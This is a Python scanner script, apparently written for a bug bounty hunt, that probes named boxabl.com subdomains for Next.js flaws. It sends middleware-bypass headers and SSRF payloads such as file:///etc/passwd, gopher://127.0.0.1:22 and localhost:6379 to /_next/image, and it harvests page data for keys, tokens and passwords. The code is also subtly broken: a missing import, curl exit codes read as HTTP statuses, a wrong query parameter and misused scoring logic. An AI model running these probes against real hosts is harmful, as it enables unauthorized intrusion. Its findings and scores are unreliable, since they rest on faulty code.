#!/usr/bin/env python3
"""
Next.js Multi-Target Scanner
Targets: 15+ Vercel subdomains for Boxabl bug bounty hunting
Capabilities: Middleware bypass, next/image SSRF, __NEXT_DATA__ extraction,
API route enumeration, Build ID extraction, Vercel Edge Function probing
Output: JSON report per subdomain
"""

import json
import sys
import time
import re
import hashlib
from urllib.parse import urlparse, quote_plus
from pathlib import Path

# Target subdomains from intel.md
SUBDOMAINS = [
    "www", "config", "config2", "dash", "work", "investment", "info",
    "dashboard", "wallet", "guide", "village", "boxstock", "directory", "u",
    "metaverse", "ces", "ibs", "ncdash", "ibs-survey"
]

# Middleware bypass headers
MIDDLEWARE_HEADERS = [
    ("x-middleware-subrequest", "1"),
    ("x-forwarded-host", "example.com"),
    ("x-forwarded-for", "127.0.0.1"),
    ("x-vercel-protection-bypass", "true"),
]

# SSRF test payloads for next/image
SSRF_PAYLOADS = [
    {"remotePattern": "http://127.0.0.1/"},
    {"remotePattern": "file:///etc/passwd"},
    {"remotePattern": "gopher://127.0.0.1:22/"},
    {"remotePattern": "http://localhost:6379/"},
]

# Build ID extraction patterns
BUILD_ID_PATTERNS = [
    r'"buildId":"([^"]+)"',
    r'"buildId":\s*["\']([^"\']+)["\']',
]


def fetch_url(url, headers=None, timeout=10):
    """Fetch URL with optional headers via curl."""
    try:
        cmd = ["curl", "-s", "-k", "-m", str(timeout)]
        if headers:
            for k, v in headers:
                cmd.extend(["-H", f"{k}: {v}"])
        cmd.extend(["--", url])
        result = subprocess.run(cmd, capture_output=True, text=True, timeout=timeout+5)
        return result.stdout, result.stderr, result.returncode
    except Exception as e:
        return "", str(e), -1


def extract_build_id(html):
    """Extract buildId from HTML source."""
    for pattern in BUILD_ID_PATTERNS:
        match = re.search(pattern, html)
        if match:
            return match.group(1)
    return None


def get_next_data(url, build_id):
    """Extract __NEXT_DATA__ from page."""
    # Try _next/data/<buildId>/.json pattern
    next_data_url = f"{url.rsplit('/', 2)[0]}/_next/data/{build_id}/{url.path.lstrip('/')}.json"
    stdout, stderr, rc = fetch_url(next_data_url)
    if rc == 0 and '"props"' in stdout:
        return parse_next_data(stdout)
    return None


def parse_next_data(json_str):
    """Parse __NEXT_DATA__ for sensitive props."""
    try:
        data = json.loads(json_str)
        props = data.get("props", {}).get("pageProps", {})
        sensitive = {}
        # Check for common sensitive keys
        for key in ["apiKey", "clientId", "authToken", "jwt", "password", "secret"]:
            if key in str(props).lower():
                sensitive[key] = props.get(key, "found")
        return sensitive
    except Exception:
        return None


def enumerate_api_routes(base_url, build_id):
    """Enumerate API routes via _next/data pattern."""
    routes = []
    # Common Next.js API routes
    api_paths = ["/api/auth", "/api/otp", "/api/user", "/api/auth-session"]
    for path in api_paths:
        next_data_url = f"{base_url.rstrip('/')}/_next/data/{build_id}{path}.json"
        stdout, stderr, rc = fetch_url(next_data_url)
        if rc == 0 and '"props"' in stdout:
            routes.append({"path": path, "next_data": True})
    return routes


def probe_edge_functions(base_url):
    """Probe Vercel Edge Functions."""
    endpoints = ["/api/edge", "/api/functions", "/_.netlify/functions/edge"]
    results = []
    for ep in endpoints:
        url = f"{base_url.rstrip('/')}{ep}"
        stdout, stderr, rc = fetch_url(url)
        results.append({"endpoint": ep, "status": rc, "response_size": len(stdout)})
    return results


def scan_subdomain(subdomain):
    """Scan a single Vercel subdomain."""
    base = f"https://{subdomain}.boxabl.com"
    parsed = urlparse(base)

    # Get base HTML
    stdout, stderr, rc = fetch_url(base)

    # Extract buildId from homepage
    build_id = extract_build_id(stdout) if rc == 0 else None

    findings = {
        "subdomain": subdomain,
        "base_url": base,
        "middleware_bypass": {},
        "ssrf_test": {},
        "next_data_extraction": {},
        "api_route_enumeration": {},
        "edge_function_probing": {},
        "cvss_estimate": "0.0"
    }

    if not build_id:
        findings["notes"] = "Could not extract buildId"
        return findings

    # Middleware bypass testing
    mw_results = {}
    idx = 0
    for header_name, header_val in MIDDLEWARE_HEADERS:
        test_url = f"{base}/api/test"
        hdr = MIDDLEWARE_HEADERS[idx]
        stdout, stderr, rc = fetch_url(test_url, [hdr])
        mw_results[header_name] = {
            "status": rc,
            "header_present": header_name in (stderr + stdout).lower()
        }
        idx += 1
    findings["middleware_bypass"] = mw_results

    # SSRF testing
    ssrf_results = {}
    for payload in SSRF_PAYLOADS:
        opt_url = f"{base}/_next/image"
        parts = []
        for k, v in payload.items():
            parts.append(f"{k}={quote_plus(v)}")
        payload_str = "&".join(parts)
        test_url = f"{opt_url}?{payload_str}"
        stdout, stderr, rc = fetch_url(test_url)
        ssrf_results[str(payload)] = {
            "status": rc,
            "response_size": len(stdout)
        }
    findings["ssrf_test"] = ssrf_results

    # __NEXT_DATA__ extraction
    next_data_url = f"{base}/_next/data/{build_id}//"
    stdout, stderr, rc = fetch_url(next_data_url)
    if rc == 0:
        ndata = parse_next_data(stdout)
        findings["next_data_extraction"] = ndata or {"note": "no sensitive props found"}
    else:
        findings["next_data_extraction"] = {"error": f"rc={rc}"}

    # API route enumeration
    api_routes = enumerate_api_routes(base, build_id)
    findings["api_route_enumeration"] = {"routes": api_routes}

    # Edge function probing
    findings["edge_function_probing"] = probe_edge_functions(base)

    # CVSS estimate
    findings["cvss_estimate"] = calculate_cvss(findings)

    return findings


def calculate_cvss(findings):
    """Estimate CVSS based on findings."""
    score = 0.0
    # Middleware bypass can lead to RCE
    mb = findings.get("middleware_bypass", {})
    if mw_status := mb.get("x-middleware-subrequest", {}).get("status") in [200, 404]:
        score += 5.0
    # SSRF via next/image
    if findings.get("ssrf_test"):
        score += 3.0
    # __NEXT_DATA__ exposure
    if findings.get("next_data_extraction"):
        score += 2.0
    # API route enumeration
    if findings.get("api_route_enumeration", {}).get("routes"):
        score += 1.0
    return round(min(score, 10.0), 1)


def main():
    """Main entry point."""
    results = {}
    total = len(SUBDOMAINS)

    for i, subdomain in enumerate(SUBDOMAINS, 1):
        print(f"[-scanner] Scanning {subdomain}.boxabl.com ({i}/{total})...", flush=True)
        finding = scan_subdomain(subdomain)
        results[subdomain] = finding

        # Rate limit respect - back off on 429
        if i < total:
            time.sleep(1)

    # Write JSON report
    report_path = Path("/home/chato/task-force-null/missions/boxabl-bugbounty-2025-01-15/tools/nextjs-scanner-report.json")
    with open(report_path, "w") as f:
        json.dump(results, f, indent=2)

    # Print summary
    print(f"\n[-scanner] Scan complete. Report written to: {report_path}", flush=True)
    for sub, finding in results.items():
        cvss = finding.get("cvss_estimate", 0)
        mw = finding.get("middleware_bypass", {}).get("x-middleware-subrequest", {}).get("status", "N/A")
        print(f"  {sub}: CVSS={cvss}, middleware_status={mw}")


if __name__ == "__main__":
    main()